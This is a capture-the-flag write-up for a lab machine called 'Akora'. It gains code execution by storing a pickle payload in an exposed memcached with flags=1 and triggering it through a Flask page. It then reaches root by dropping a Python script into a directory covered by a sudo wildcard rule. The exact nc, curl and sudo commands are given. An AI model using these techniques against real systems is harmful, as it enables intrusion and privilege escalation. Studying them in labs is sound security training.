## The box

Akora is a Flask app on 1337 with only two routes, / and /api/now, and a memcached instance exposed on 11211. The app reads a per-IP note from memcached with python-memcached, and values stored with flags=1 get unpickled on read. That is the whole RCE.

## Pickle via memcached flags

The note key per IP is flask_cache_<ip>, written on first visit. The memcached set flags field is client controlled, so a raw pickle with an os.system payload stored with flags=1 executes on the next page render:

```bash
$ printf 'set flask_cache_10.10.0.186 1 0 %d\r\n%s\r\n' "$(wc -c < p.bin)" "$(cat p.bin)" | nc 10.10.0.186 11211
$ curl -s http://target:1337/
uid=1000(akora)
$ cat /home/akora/user.txt
nestcon{akora_user_6e97ec8c5028}
```

Details: the page renders the stored value as a bytes repr, flags=0 renders raw text, flags=1 unpickles, flags=2 coerces to int and 500s. /api/now is a decoy clock, there is no time gating anywhere, and the box reaches the operator IP directly, so exfil over HTTP to a local listener works.

## Root, the sudo wildcard

sudo -l shows (root) NOPASSWD: /usr/bin/python3 /opt/akora/*.py, and /opt/akora is owned by the akora user. Writing a script there and running it through the sudo rule is direct:

```bash
$ echo "import os; os.system('cat /root/root.txt > /tmp/rf; chmod 644 /tmp/rf')" > /opt/akora/x.py
$ sudo python3 /opt/akora/x.py
$ cat /tmp/rf
nestcon{akora_root_8bbd327895e1}
```
